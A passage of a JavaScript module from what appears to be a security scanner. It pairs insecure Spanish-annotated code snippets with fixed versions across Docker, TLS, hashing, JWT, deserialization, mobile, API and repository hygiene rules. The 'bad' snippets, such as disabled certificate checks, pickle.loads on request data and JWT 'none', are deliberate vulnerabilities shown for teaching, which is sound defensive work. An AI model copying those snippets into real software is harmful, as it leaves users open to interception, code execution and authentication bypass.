  },
  'cfg-docker-privileged': {
    code: [ex('yaml', `
      services:
        app:
          privileged: true
    `, `
      services:
        app:
          cap_drop: [ALL]
          cap_add: [NET_BIND_SERVICE]   # solo lo que haga falta
          security_opt: ["no-new-privileges:true"]
    `)],
    refs: [CWE(250, 'ejecución con privilegios innecesarios'), R.docker],
  },
  'cfg-open-ssh': {
    code: [ex('tf', `
      ingress {
        from_port   = 22
        to_port     = 22
        cidr_blocks = ["0.0.0.0/0"]
      }
    `, `
      ingress {
        from_port   = 22
        to_port     = 22
        cidr_blocks = ["203.0.113.10/32"]   # tu IP o la de la VPN/bastión
      }
    `)],
    refs: [CWE(284, 'control de acceso incorrecto'), R.network],
  },
  'cfg-php-errors': { ...DEBUG, refs: [CWE(209, 'información sensible en mensajes de error'), R.php], code: [ex('php', `
      ini_set("display_errors", "1");
    `, `
      ini_set("display_errors", "0");
      ini_set("log_errors", "1");   // los errores van al log del servidor
    `)] },

  // ───────────── Criptografía ─────────────
  'crypto-tls-off': { ...TLS_OFF, code: [ex('js', `
      process.env.NODE_TLS_REJECT_UNAUTHORIZED = "0";
      https.request({ host, rejectUnauthorized: false });
    `, `
      // Verificación activa (por defecto). Para una CA propia:
      https.request({ host, ca: fs.readFileSync("ca-interna.pem") });
    `), ex('py', `
      requests.get(url, verify=False)
    `, `
      requests.get(url)                              # verifica por defecto
      requests.get(url, verify="/ruta/ca-interna.pem")  # CA propia
    `), ex('go', `
      tr := &http.Transport{TLSClientConfig: &tls.Config{InsecureSkipVerify: true}}
    `, `
      pool, _ := x509.SystemCertPool()
      pool.AppendCertsFromPEM(caInterna)
      tr := &http.Transport{TLSClientConfig: &tls.Config{RootCAs: pool}}
    `)] },
  'crypto-weak-hash': {
    code: [ex('js', `
      const hash = crypto.createHash("md5").update(password).digest("hex");
    `, `
      // Contraseñas: un algoritmo lento y con sal
      const hash = await bcrypt.hash(password, 12);
      // Integridad: crypto.createHash("sha256")
    `), ex('py', `
      hashlib.md5(password.encode()).hexdigest()
    `, `
      from argon2 import PasswordHasher
      hash = PasswordHasher().hash(password)
    `), ex('java', `
      MessageDigest.getInstance("SHA-1");
    `, `
      // Contraseñas: BCryptPasswordEncoder / Argon2PasswordEncoder (Spring Security)
      MessageDigest.getInstance("SHA-256");  // integridad
    `), ex('php', `
      $hash = md5($password);
    `, `
      $hash = password_hash($password, PASSWORD_DEFAULT);
      $ok = password_verify($password, $hash);
    `)],
    refs: [CWE(328, 'hash débil'), CWE(916, 'hash de contraseñas sin suficiente coste'), R.passwords],
  },
  'crypto-weak-cipher': {
    code: [ex('js', `
      const c = crypto.createCipher("des", password);
    `, `
      const iv = crypto.randomBytes(12);
      const c = crypto.createCipheriv("aes-256-gcm", key, iv); // key: 32 bytes de un KMS/entorno
      const data = Buffer.concat([c.update(texto), c.final()]);
      const tag = c.getAuthTag();  // guarda iv + tag + data
    `), ex('java', `
      Cipher c = Cipher.getInstance("AES/ECB/PKCS5Padding");
    `, `
      Cipher c = Cipher.getInstance("AES/GCM/NoPadding");
      c.init(Cipher.ENCRYPT_MODE, key, new GCMParameterSpec(128, ivAleatorio));
    `), ex('py', `
      cipher = AES.new(key, AES.MODE_ECB)
    `, `
      from cryptography.hazmat.primitives.ciphers.aead import AESGCM
      nonce = os.urandom(12)
      ct = AESGCM(key).encrypt(nonce, datos, None)
    `)],
    refs: [CWE(327, 'algoritmo criptográfico roto o inseguro'), R.crypto],
  },
  'crypto-weak-random': {
    code: [ex('js', `
      const token = Math.random().toString(36).slice(2);
    `, `
      const token = crypto.randomUUID();                       // o:
      const token2 = crypto.randomBytes(32).toString("base64url");
    `), ex('py', `
      code = random.randint(100000, 999999)
    `, `
      import secrets
      code = secrets.randbelow(900000) + 100000
      token = secrets.token_urlsafe(32)
    `), ex('java', `
      String token = Long.toString(new Random().nextLong());
    `, `
      byte[] b = new byte[32];
      new SecureRandom().nextBytes(b);
      String token = Base64.getUrlEncoder().withoutPadding().encodeToString(b);
    `), ex('php', `
      $token = md5(rand());
    `, `
      $token = bin2hex(random_bytes(32));
    `)],
    refs: [CWE(338, 'generador de números aleatorios débil'), R.crypto],
  },
  'crypto-http': { ...CLEARTEXT, code: [ex('js', `
      fetch("http://api.miapp.com/login", { method: "POST", body });
    `, `
      fetch("https://api.miapp.com/login", { method: "POST", body });
    `)] },

  // ───────────── Autenticación ─────────────
  'auth-jwt-none': {
    code: [ex('js', `
      jwt.verify(token, secret, { algorithms: ["HS256", "none"] });
    `, `
      jwt.verify(token, secret, { algorithms: ["HS256"] });
    `), ex('py', `
      jwt.decode(token, key, algorithms=["HS256", "none"])
    `, `
      jwt.decode(token, key, algorithms=["HS256"])
    `)],
    refs: [CWE(347, 'verificación incorrecta de firma criptográfica'), R.jwt],
  },
  'auth-jwt-noverify': {
    code: [ex('py', `
      data = jwt.decode(token, options={"verify_signature": False})
    `, `
      data = jwt.decode(token, SECRET, algorithms=["HS256"])  # verifica firma y caducidad
    `), ex('js', `
      jwt.verify(token, secret, { ignoreExpiration: true });
    `, `
      jwt.verify(token, secret, { algorithms: ["HS256"] });
    `)],
    refs: [CWE(347, 'verificación incorrecta de firma criptográfica'), R.jwt],
  },
  'auth-jwt-decode-js': {
    code: [ex('js', `
      const user = jwt.decode(req.headers.authorization.split(" ")[1]);
      if (user.role === "admin") { … }
    `, `
      const user = jwt.verify(req.headers.authorization.split(" ")[1], process.env.JWT_SECRET, { algorithms: ["HS256"] });
      if (user.role === "admin") { … }
    `)],
    refs: [CWE(347, 'verificación incorrecta de firma criptográfica'), R.jwt],
  },
  'auth-jwt-weak-secret': {
    code: [ex('js', `
      const token = jwt.sign(payload, "secret123");
    `, `
      // Secreto largo y aleatorio: openssl rand -base64 48
      const token = jwt.sign(payload, process.env.JWT_SECRET, { algorithm: "HS256", expiresIn: "15m" });
    `), ex('py', `
      jwt.encode(payload, "changeme", algorithm="HS256")
    `, `
      jwt.encode(payload, os.environ["JWT_SECRET"], algorithm="HS256")
    `)],
    refs: [CWE(321, 'clave criptográfica escrita en el código'), R.jwt],
  },
  'auth-default-creds': {
    code: [ex('js', `
      await User.create({ username: "admin", password: await bcrypt.hash("admin", 12), role: "admin" });
    `, `
      // La primera vez, pide crear el administrador con una contraseña fuerte,
      // o lee una contraseña inicial aleatoria del entorno y obliga a cambiarla.
      await User.create({ username: "admin", password: await bcrypt.hash(process.env.ADMIN_INITIAL_PASSWORD, 12), role: "admin", mustChangePassword: true });
    `)],
    refs: [CWE(1392, 'credenciales por defecto'), R.authn],
  },

  // ───────────── Integridad ─────────────
  'int-pickle': { ...DESER, code: [ex('py', `
      data = pickle.loads(request.data)
    `, `
      data = json.loads(request.data)
    `)] },
  'int-yaml': { ...DESER, code: [ex('py', `
      config = yaml.load(texto)
    `, `
      config = yaml.safe_load(texto)
    `)] },
  'int-php-unserialize': { ...DESER, code: [ex('php', `
      $cart = unserialize($_COOKIE["cart"]);
    `, `
      $cart = json_decode($_COOKIE["cart"] ?? "[]", true);
      // Si no queda otra: unserialize($s, ["allowed_classes" => false]);
    `)] },
  'int-java-deser': { ...DESER, code: [ex('java', `
      ObjectInputStream in = new ObjectInputStream(request.getInputStream());
      Order o = (Order) in.readObject();
    `, `
      Order o = new ObjectMapper().readValue(request.getInputStream(), Order.class);
      // Si debes usar ObjectInputStream: in.setObjectInputFilter(filtro con clases permitidas)
    `)] },
  'int-node-serialize': { ...DESER, code: [ex('js', `
      const serialize = require("node-serialize");
      const obj = serialize.unserialize(req.cookies.profile);
    `, `
      const obj = JSON.parse(Buffer.from(req.cookies.profile, "base64").toString());
    `)] },
  'int-sri': {
    code: [ex('html', `
      <script src="https://cdn.example.com/lib@1.2.3/lib.min.js"></script>
    `, `
      <script src="https://cdn.example.com/lib@1.2.3/lib.min.js"
              integrity="sha384-…"
              crossorigin="anonymous"></script>
    `)],
    refs: [CWE(353, 'falta de comprobación de integridad'), R.sri, R.thirdJs],
  },
  'int-gha-unpinned': {
    code: [ex('yaml', `
      - uses: some-org/deploy-action@v2
    `, `
      - uses: some-org/deploy-action@8f4b7f84864484a7bf31766abe9204da3cbe65b3 # v2.1.0
    `)],
    refs: [CWE(829, 'inclusión de funcionalidad de una fuente no confiable'), R.ghaHardening, R.supply],
  },
  'int-gha-prt': {
    code: [ex('yaml', `
      on: pull_request_target
      jobs:
        test:
          steps:
            - uses: actions/checkout@v4
              with: { ref: \${{ github.event.pull_request.head.sha }} }
            - run: npm install && npm test
    `, `
      on: pull_request          # el código de la PR se ejecuta sin secretos
      jobs:
        test:
          permissions: { contents: read }
          steps:
            - uses: actions/checkout@v4
            - run: npm ci && npm test
    `)],
    refs: [CWE(829, 'inclusión de funcionalidad de una fuente no confiable'), R.pwnRequest, R.cicd],
  },
  'docker-add-url': {
    code: [ex('docker', `
      ADD https://example.com/tool.tar.gz /opt/
    `, `
      ADD --checksum=sha256:4b1f…e9 https://example.com/tool.tar.gz /opt/
    `)],
    refs: [CWE(494, 'descarga de código sin comprobar su integridad'), R.docker],
  },
  'docker-latest': {
    code: [ex('docker', `
      FROM node:latest
    `, `
      FROM node:22.11-alpine
      # Aún mejor, fija también el digest: FROM node:22.11-alpine@sha256:…
    `)],
    refs: [CWE(1357, 'dependencia de componentes insuficientemente fiables'), R.docker],
  },
  'docker-secret-env': {
    code: [ex('docker', `
      ENV DB_PASSWORD=S3cr3t
      RUN npm config set //registry.npmjs.org/:_authToken=npm_AbC…
    `, `
      # En tiempo de ejecución: docker run -e DB_PASSWORD … (o Docker/K8s secrets)
      # Al construir: RUN --mount=type=secret,id=npmrc,target=/root/.npmrc npm ci
    `)],
    refs: [CWE(798, 'credenciales escritas en el código'), R.docker, R.secrets],
  },

  // ───────────── Registros y errores ─────────────
  'log-sensitive': {
    code: [ex('js', `
      logger.info("Login", { email, password });
      console.log("Token:", token);
    `, `
      logger.info("Login", { email, ok: true });
      // Si registras objetos, oculta campos: redact: ["password", "token", "authorization"]
    `), ex('py', `
      logger.info(f"login {user} con password {password}")
    `, `
      logger.info("login correcto para %s", user)
    `)],
    refs: [CWE(532, 'información sensible en los registros'), R.logging],
  },
  'exc-empty-catch': {
    code: [ex('js', `
      try { user = verifyToken(token); } catch (e) {}
    `, `
      try {
        user = verifyToken(token);
      } catch (e) {
        logger.warn("Token no válido", { err: e.message });
        return res.status(401).end();
      }
    `), ex('java', `
      try { validate(input); } catch (Exception e) { }
    `, `
      try {
        validate(input);
      } catch (ValidationException e) {
        log.warn("Entrada no válida", e);
        throw new ResponseStatusException(HttpStatus.BAD_REQUEST);
      }
    `)],
    refs: [CWE(390, 'error detectado sin ninguna acción'), R.errors],
  },
  'exc-bare-except': {
    code: [ex('py', `
      try:
          check_permission(user, doc)
      except:
          pass
    `, `
      try:
          check_permission(user, doc)
      except PermissionDenied:
          logger.warning("Acceso denegado a %s para %s", doc.id, user.id)
          raise
    `)],
    refs: [CWE(396, 'captura de excepciones genérica'), R.errors],
  },
  'exc-stack-leak': {
    ...DEBUG,
    refs: [CWE(209, 'información sensible en mensajes de error'), R.errors],
    code: [ex('js', `
      app.use((err, req, res, next) => res.status(500).send(err.stack));
    `, `
      app.use((err, req, res, next) => {
        logger.error(err);                                  // detalles solo en el servidor
        res.status(500).json({ error: "Algo salió mal" });  // mensaje genérico
      });
    `), ex('py', `
      return {"error": traceback.format_exc()}, 500
    `, `
      app.logger.exception("Error no controlado")
      return {"error": "Algo salió mal"}, 500
    `)],
  },

  // ───────────── Móvil ─────────────
  'mob-android-debuggable': {
    code: [ex('xml', `
      <application android:debuggable="true" …>
    `, `
      <application …>
      <!-- Sin el atributo: Gradle lo pone a true solo en el buildType "debug" -->
    `)],
    refs: [CWE(489, 'código de depuración activo'), R.androidRisks, R.masvs],
  },
  'mob-android-backup': {
    code: [ex('xml', `
      <application android:allowBackup="true" …>
    `, `
      <application android:allowBackup="false" …>
      <!-- O excluye lo sensible: android:dataExtractionRules="@xml/data_extraction_rules" -->
    `)],
    refs: [CWE(530, 'exposición de archivos de copia de seguridad'), R.androidRisks, R.masvs],
  },
  'mob-android-cleartext': { ...CLEARTEXT, refs: [CWE(319, 'transmisión de información sensible sin cifrar'), R.androidNet, R.masvs], code: [ex('xml', `
      <application android:usesCleartextTraffic="true" …>
    `, `
      <application android:networkSecurityConfig="@xml/network_security_config" …>
      <!-- res/xml/network_security_config.xml: solo http para el servidor local de pruebas -->
      <network-security-config>
        <domain-config cleartextTrafficPermitted="true">
          <domain includeSubdomains="false">10.0.2.2</domain>
        </domain-config>
      </network-security-config>
    `)] },
  'mob-android-provider-exported': {
    code: [ex('xml', `
      <provider android:name=".DataProvider" android:authorities="com.tuapp.provider" android:exported="true" />
    `, `
      <provider android:name=".DataProvider" android:authorities="com.tuapp.provider" android:exported="false" />
      <!-- Si otras apps tuyas lo usan: android:readPermission con protectionLevel="signature" -->
    `)],
    refs: [CWE(926, 'componente Android exportado indebidamente'), R.androidRisks, R.masvs],
  },
  'mob-webview-js-bridge': {
    code: [ex('java', `
      webView.getSettings().setJavaScriptEnabled(true);
      webView.addJavascriptInterface(new Bridge(), "Android");
      webView.loadUrl(urlDelServidor);
    `, `
      // Solo contenido propio por HTTPS y orígenes permitidos
      WebViewCompat.addWebMessageListener(webView, "Android",
          Set.of("https://app.miapp.com"), (view, message, origin, isMain, reply) -> { … });
    `)],
    refs: [CWE(749, 'método o función peligrosa expuesta'), R.androidRisks, R.masvs],
  },
  'mob-webview-file-access': {
    code: [ex('java', `
      settings.setAllowFileAccessFromFileURLs(true);
      settings.setAllowUniversalAccessFromFileURLs(true);
    `, `
      // Contenido local servido como https:// con WebViewAssetLoader
      WebViewAssetLoader loader = new WebViewAssetLoader.Builder()
          .addPathHandler("/assets/", new WebViewAssetLoader.AssetsPathHandler(this)).build();
    `)],
    refs: [CWE(200, 'exposición de información sensible'), R.androidRisks, R.masvs],
  },
  'mob-world-readable': {
    code: [ex('java', `
      getSharedPreferences("prefs", Context.MODE_WORLD_READABLE);
    `, `
      getSharedPreferences("prefs", Context.MODE_PRIVATE);
    `)],
    refs: [CWE(732, 'permisos incorrectos en un recurso crítico'), R.androidRisks, R.masvs],
  },
  'mob-ssl-error-proceed': { ...TLS_OFF, refs: [CWE(295, 'validación incorrecta de certificados'), R.androidNet, R.masvs], code: [ex('java', `
      @Override
      public void onReceivedSslError(WebView v, SslErrorHandler handler, SslError error) {
          handler.proceed();
      }
    `, `
      @Override
      public void onReceivedSslError(WebView v, SslErrorHandler handler, SslError error) {
          handler.cancel();   // o no sobrescribas el método
      }
    `)] },
  'mob-trust-all-certs': { ...TLS_OFF, refs: [CWE(295, 'validación incorrecta de certificados'), R.androidNet, R.masvs], code: [ex('java', `
      TrustManager[] trustAll = { new X509TrustManager() {
          public void checkServerTrusted(X509Certificate[] c, String a) { }
          …
      }};
    `, `
      // Usa la validación por defecto. Para una CA propia, declárala en
      // res/xml/network_security_config.xml (<trust-anchors>), no en código.
      OkHttpClient client = new OkHttpClient();
    `), ex('dart', `
      client.badCertificateCallback = (cert, host, port) => true;
    `, `
      // Sin badCertificateCallback: se valida el certificado.
      // Para pinning: SecurityContext con tu certificado o el paquete http_certificate_pinning.
    `), ex('swift', `
      completionHandler(.useCredential, URLCredential(trust: challenge.protectionSpace.serverTrust!))
    `, `
      completionHandler(.performDefaultHandling, nil)  // validación del sistema
    `)] },
  'mob-ios-ats': { ...CLEARTEXT, refs: [CWE(319, 'transmisión de información sensible sin cifrar'), R.appleAts, R.masvs], code: [ex('plist', `
      <key>NSAppTransportSecurity</key>
      <dict>
        <key>NSAllowsArbitraryLoads</key><true/>
      </dict>
    `, `
      <key>NSAppTransportSecurity</key>
      <dict>
        <key>NSExceptionDomains</key>
        <dict>
          <key>legacy.partner.com</key>
          <dict><key>NSExceptionAllowsInsecureHTTPLoads</key><true/></dict>
        </dict>
      </dict>
    `)] },
  'mob-insecure-storage': {
    code: [ex('java', `
      prefs.edit().putString("auth_token", token).apply();
    `, `
      MasterKey key = new MasterKey.Builder(ctx).setKeyScheme(MasterKey.KeyScheme.AES256_GCM).build();
      SharedPreferences secure = EncryptedSharedPreferences.create(ctx, "secure", key,
          EncryptedSharedPreferences.PrefKeyEncryptionScheme.AES256_SIV,
          EncryptedSharedPreferences.PrefValueEncryptionScheme.AES256_GCM);
      secure.edit().putString("auth_token", token).apply();
    `), ex('swift', `
      UserDefaults.standard.set(token, forKey: "auth_token")
    `, `
      // Guárdalo en el Keychain (o con una librería como KeychainAccess)
      let query: [String: Any] = [kSecClass as String: kSecClassGenericPassword,
                                  kSecAttrAccount as String: "auth_token",
                                  kSecValueData as String: Data(token.utf8),
                                  kSecAttrAccessible as String: kSecAttrAccessibleWhenUnlockedThisDeviceOnly]
      SecItemAdd(query as CFDictionary, nil)
    `), ex('js', `
      await AsyncStorage.setItem("token", token);
    `, `
      import * as SecureStore from "expo-secure-store";
      await SecureStore.setItemAsync("token", token);
    `), ex('dart', `
      prefs.setString("token", token);
    `, `
      const storage = FlutterSecureStorage();
      await storage.write(key: "token", value: token);
    `)],
    refs: [CWE(312, 'información sensible guardada sin cifrar'), R.mobile, R.masvs],
  },
  'mob-ios-keychain-always': {
    code: [ex('swift', `
      kSecAttrAccessible as String: kSecAttrAccessibleAlways
    `, `
      kSecAttrAccessible as String: kSecAttrAccessibleWhenUnlockedThisDeviceOnly
    `)],
    refs: [CWE(522, 'credenciales insuficientemente protegidas'), R.masvs],
  },
  'mob-no-obfuscation': {
    code: [ex('gradle', `
      buildTypes {
          release { minifyEnabled false }
      }
    `, `
      buildTypes {
          release {
              minifyEnabled true
              shrinkResources true
              proguardFiles getDefaultProguardFile('proguard-android-optimize.txt'), 'proguard-rules.pro'
          }
      }
    `)],
    refs: [CWE(693, 'fallo de mecanismo de protección'), R.masvs],
  },

  // ───────────── API ─────────────
  'api-mass-assign-js': { ...MASS, code: [ex('js', `
      await User.update(req.body, { where: { id: req.user.id } });
    `, `
      const { name, email } = req.body;   // solo los campos permitidos
      await User.update({ name, email }, { where: { id: req.user.id } });
    `)] },
  'api-mass-assign-rails': { ...MASS, refs: [CWE(915, 'asignación masiva de atributos'), R.massAssign, R.rails], code: [ex('rb', `
      @user.update(params.require(:user).permit!)
    `, `
      @user.update(params.require(:user).permit(:name, :email))
    `)] },
  'api-mass-assign-php': { ...MASS, refs: [CWE(915, 'asignación masiva de atributos'), R.massAssign, R.laravel], code: [ex('php', `
      class User extends Model { protected $guarded = []; }
      $user->update($request->all());
    `, `
      class User extends Model { protected $fillable = ["name", "email"]; }
      $user->update($request->validated());
    `)] },
  'api-serializer-all-fields': { ...MASS, refs: [CWE(915, 'asignación masiva de atributos'), R.massAssign, R.django], code: [ex('py', `
      class UserSerializer(serializers.ModelSerializer):
          class Meta:
              model = User
              fields = "__all__"
    `, `
      class UserSerializer(serializers.ModelSerializer):
          class Meta:
              model = User
              fields = ["id", "name", "email"]
              read_only_fields = ["id"]
    `)] },
  'api-unbounded-limit': {
    code: [ex('js', `
      const items = await Product.findAll({ limit: req.query.limit });
    `, `
      const limit = Math.min(Math.max(parseInt(req.query.limit, 10) || 20, 1), 100);
      const items = await Product.findAll({ limit });
    `), ex('py', `
      items = Product.objects.all()[: int(request.GET["limit"])]
    `, `
      limit = min(max(int(request.GET.get("limit", 20)), 1), 100)
      items = Product.objects.all()[:limit]
    `)],
    refs: [CWE(770, 'reserva de recursos sin límites'), R.rest, R.dos],
  },
  'api-graphql-introspection': {
    code: [ex('js', `
      const server = new ApolloServer({ typeDefs, resolvers, introspection: true });
    `, `
      const server = new ApolloServer({ typeDefs, resolvers, introspection: process.env.NODE_ENV !== "production" });
    `)],
    refs: [CWE(200, 'exposición de información sensible'), R.graphql],
  },
  'api-graphql-no-limits': {
    code: [ex('js', `
      const server = new ApolloServer({ typeDefs, resolvers });
    `, `
      import depthLimit from "graphql-depth-limit";
      const server = new ApolloServer({ typeDefs, resolvers, validationRules: [depthLimit(7)] });
      // y limita también el coste por consulta (graphql-query-complexity)
    `)],
    refs: [CWE(770, 'reserva de recursos sin límites'), R.graphql],
  },
  'api-admin-no-auth': {
    code: [ex('js', `
      app.get("/admin/users", async (req, res) => res.json(await User.findAll()));
    `, `
      const requireAdmin = (req, res, next) => (req.user?.role === "admin" ? next() : res.status(403).end());
      app.use("/admin", requireAuth, requireAdmin);
      app.get("/admin/users", async (req, res) => res.json(await User.findAll()));
    `)],
    refs: [CWE(306, 'falta de autenticación en una función crítica'), R.authz],
  },
  'api-bola-js': { ...BOLA, code: [ex('js', `
      app.get("/api/orders/:id", async (req, res) => {
        res.json(await Order.findByPk(req.params.id));
      });
    `, `
      app.get("/api/orders/:id", async (req, res) => {
        const order = await Order.findOne({ where: { id: req.params.id, userId: req.user.id } });
        if (!order) return res.status(404).end();
        res.json(order);
      });
    `)] },
  'api-bola-py': { ...BOLA, code: [ex('py', `
      def order_detail(request, pk):
          return JsonResponse(model_to_dict(Order.objects.get(pk=pk)))
    `, `
      def order_detail(request, pk):
          order = get_object_or_404(Order, pk=pk, owner=request.user)
          return JsonResponse(model_to_dict(order))
    `)] },

  // ───────────── Archivos que no deberían estar ─────────────
  'file-env': {
    code: [ex('text', `
      .env                 ← con valores reales, subido al repositorio
    `, `
      # .gitignore
      .env
      .env.*
      !.env.example        ← solo nombres de variables, sin valores reales
    `)],
    refs: [CWE(538, 'información sensible en archivos accesibles'), R.secrets],
  },
  'file-key': {
    code: [ex('text', `
      certs/server.key
      deploy/id_ed25519
    `, `
      # .gitignore
      *.key
      *.pem
      id_rsa*
      id_ed25519*
    `)],
    refs: [CWE(321, 'clave criptográfica escrita en el código'), R.keys],
  },
  'file-credentials': {
    code: [ex('text', `
      credentials.json
      .aws/credentials
      .npmrc  (con _authToken)
    `, `
      # .gitignore
      credentials.json
      .aws/
      .npmrc
      # En CI: secretos del proveedor (GitHub Actions secrets, etc.)
    `)],
    refs: [CWE(538, 'información sensible en archivos accesibles'), R.secrets],
  },
  'file-db': {
    code: [ex('text', `
      backup/dump-2024-05-01.sql
      data/app.sqlite3
    `, `
      # .gitignore
      *.sql
      *.sqlite*
      *.db
      backup/
      # Para pruebas, usa datos inventados (fixtures o seeds)
    `)],
    refs: [CWE(530, 'exposición de archivos de copia de seguridad')],
  },

  // ───────────── Proyecto ─────────────
  'repo-no-security-md': {
    code: [ex('md', `
      (no hay SECURITY.md)
    `, `
      # Política de seguridad
      Si encuentras una vulnerabilidad, escríbenos a security@miapp.com
      (o usa "Report a vulnerability" en la pestaña Security de GitHub).
      Respondemos en un máximo de 5 días laborables. Por favor, no la publiques
      hasta que haya una corrección.
    `)],
    refs: [R.securityPolicy, R.disclosure],
  },
  'repo-no-dep-updates': {
    code: [ex('yaml', `
      (no hay .github/dependabot.yml)
    `, `
      # .github/dependabot.yml
      version: 2
      updates:
        - package-ecosystem: "npm"     # pip, maven, gradle, nuget, pub, swift…
          directory: "/"
          schedule: { interval: "weekly" }
    `)],
    refs: [R.dependabot, R.deps],
  },
  'repo-no-lockfile': {
    code: [ex('sh', `
      npm install    # en CI, sin package-lock.json
    `, `
      npm install    # en local: genera package-lock.json y súbelo al repositorio
      npm ci         # en CI y producción: instala exactamente lo del lockfile
    `)],
    refs: [CWE(1357, 'dependencia de componentes insuficientemente fiables'), R.npm, R.supply],
  },
  'deps-wildcard': {
    code: [ex('json', `
      "dependencies": {
        "left-pad": "*",
        "utils": "github:alguien/utils"
      }
    `, `
      "dependencies": {
        "left-pad": "^1.3.0",
        "utils": "^2.4.1"
      }
    `)],
    refs: [CWE(1357, 'dependencia de componentes insuficientemente fiables'), R.npm, R.supply],
  },
  'deps-unpinned-py': {
    code: [ex('text', `
      # requirements.txt
      django>=3.0
      requests
    `, `
      # requirements.txt (pip freeze > requirements.txt, o pip-tools)
      django==4.2.16
      requests==2.32.3
    `)],
    refs: [CWE(1357, 'dependencia de componentes insuficientemente fiables'), R.supply],
  },
  'docker-root': {
    code: [ex('docker', `
      FROM node:22-alpine
      COPY . /app
      CMD ["node", "/app/server.js"]
    `, `
      FROM node:22-alpine
      WORKDIR /app
      COPY --chown=node:node . .
      USER node
      CMD ["node", "server.js"]
    `)],
    refs: [CWE(250, 'ejecución con privilegios innecesarios'), R.docker],
  },
  'repo-no-helmet': {
    code: [ex('js', `
      const app = express();
    `, `
      const helmet = require("helmet");
      const app = express();
      app.use(helmet());   // CSP, HSTS, X-Frame-Options, nosniff…
    `)],
    refs: [CWE(693, 'fallo de mecanismo de protección'), R.headers, R.node],
  },
  'repo-no-rate-limit': {
    code: [ex('js', `
      app.post("/login", loginHandler);
    `, `
      const rateLimit = require("express-rate-limit");
      const loginLimiter = rateLimit({ windowMs: 15 * 60 * 1000, limit: 10 });
      app.post("/login", loginLimiter, loginHandler);
    `), ex('py', `
      @app.route("/login", methods=["POST"])
      def login(): ...
    `, `
      limiter = Limiter(get_remote_address, app=app)

      @app.route("/login", methods=["POST"])
      @limiter.limit("10 per 15 minutes")
      def login(): ...
    `)],
    refs: [CWE(307, 'sin límite de intentos de autenticación'), R.credStuffing, R.authn],
  },
  'repo-no-gitignore': {
    code: [ex('text', `
      (no hay .gitignore)
    `, `
      # .gitignore (plantillas en github.com/github/gitignore)
      node_modules/
      .env
      .env.*
      *.key
      *.pem
      *.sqlite*
    `)],
    refs: [CWE(538, 'información sensible en archivos accesibles'), R.secrets],
  },

  // ───────────── Librerías ─────────────
  'dep-vulnerable': {
    code: [ex('json', `
      "lodash": "4.17.15"
    `, `
      "lodash": "4.17.21"   // la versión indicada en «Actualizar a»
    `)],
    refs: [CWE(1395, 'dependencia de un componente vulnerable'), R.deps],
  },

  // ───────────── Web publicada ─────────────
  'web-no-https': { ...CLEARTEXT, refs: [CWE(319, 'transmisión de información sensible sin cifrar'), R.tls, R.hsts], code: [ex('nginx', `
      server { listen 80; server_name miapp.com; … }
    `, `
      server { listen 80; server_name miapp.com; return 301 https://$host$request_uri; }
      server {
        listen 443 ssl; server_name miapp.com;
        add_header Strict-Transport-Security "max-age=31536000; includeSubDomains" always;
        …
      }
    `)] },
  'web-mixed': { ...CLEARTEXT, code: [ex('html', `
      <script src="http://cdn.example.com/lib.js"></script>
    `, `
      <script src="https://cdn.example.com/lib.js"></script>
    `)] },
  'web-form-http': { ...CLEARTEXT, code: [ex('html', `
      <form action="http://miapp.com/login" method="post">
    `, `
      <form action="https://miapp.com/login" method="post">
    `)] },
  'web-csp-unknown': {
    code: [ex('nginx', `
      (sin cabecera Content-Security-Policy)
    `, `
      add_header Content-Security-Policy "default-src 'self'; script-src 'self'; object-src 'none'; base-uri 'none'; frame-ancestors 'none'" always;
      # Empieza con Content-Security-Policy-Report-Only y ajústala
    `)],
    refs: [CWE(693, 'fallo de mecanismo de protección'), R.csp],
  },
};

// Lenguaje del ejemplo según el archivo afectado
const LANG_OF = [
  [/(^|\/)(Dockerfile[^/]*|[^/]+\.dockerfile|Containerfile)$/i, 'docker'],
  [/(^|\/)build\.gradle(\.kts)?$|\.gradle$/, 'gradle'],
  [/(^|\/)(firestore|database|storage)\.rules$|\.rules$/, 'rules'],
  [/(^|\/)\.env(\.|$)|\.(properties|ini)$/, 'env'],
  [/(^|\/)(nginx\.conf|\.htaccess)$|\.conf$/, 'nginx'],
  [/\.(jsx?|tsx?|mjs|cjs|vue|svelte)$/i, 'js'],
  [/\.py$/i, 'py'],
  [/\.(php|phtml)$/i, 'php'],
  [/\.(java|kt|kts|scala)$/i, 'java'],
  [/\.(cs|cshtml|razor)$/i, 'cs'],
  [/\.go$/i, 'go'],
  [/\.(rb|erb)$/i, 'rb'],
  [/\.(html?|ejs|hbs|njk|jinja2?|j2|twig|liquid)$/i, 'html'],
  [/\.(ya?ml)$/i, 'yaml'],
  [/\.(swift|m|mm)$/i, 'swift'],
  [/\.dart$/i, 'dart'],
  [/\.(tf|tfvars)$/i, 'tf'],
  [/\.plist$/i, 'plist'],
  [/\.xml$/i, 'xml'],
  [/\.json$/i, 'json'],
  [/\.(sh|bash|zsh)$/i, 'sh'],
];
export const LANG_LABEL = {
  js: 'JavaScript / TypeScript', py: 'Python', php: 'PHP', java: 'Java / Kotlin', cs: 'C#', go: 'Go', rb: 'Ruby',
  html: 'HTML / plantillas', yaml: 'YAML', docker: 'Dockerfile', xml: 'XML (Android)', plist: 'Info.plist', gradle: 'Gradle',
  swift: 'Swift', dart: 'Dart / Flutter', tf: 'Terraform', nginx: 'nginx', json: 'JSON', env: 'Configuración', sh: 'Shell',
  rules: 'Reglas de Firebase', md: 'Markdown', text: 'Archivos',
};
if (en) Object.assign(LANG_LABEL, LANG_LABEL_EN);
/** Comentarios y textos de los ejemplos de código, en inglés si toca. */
const codeText = (s) => (en ? CODE_EN.reduce((acc, [es, tr]) => acc.split(es).join(tr), s) : s);

/**
 * Explicación de un hallazgo: { attack, impact, code, refs } o null si la regla no tiene.
 * Si hay ejemplos en varios lenguajes, se elige el del archivo afectado.
 */
export { STORY, PLAIN, DEFINE };
/** Referencia CWE del problema, para quien trabaja en seguridad: «CWE-89». El nombre ya va en el título. */
export function termFor(f) {
  return EXPLAIN[f.rule]?.refs?.find((r) => r.label.startsWith('CWE-'))?.label.match(/^CWE-\d+/)?.[0] || '';
}
/** «¿Qué hemos encontrado?»: primero qué es el problema, luego lo encontrado en este proyecto. */
export function whatOf(f) {
  return DEFINE[f.rule] ? `${DEFINE[f.rule]} ${f.what}` : f.what;
}
export function explainFor(f) {
  const e = EXPLAIN[f.rule];
  if (!e) return null;
  const lang = f.file && LANG_OF.find(([re]) => re.test(f.file))?.[1];
  const pick = (lang && e.code?.find((c) => c.lang === lang)) || e.code?.[0] || null;
  const code = pick && { ...pick, bad: codeText(pick.bad), good: codeText(pick.good) };
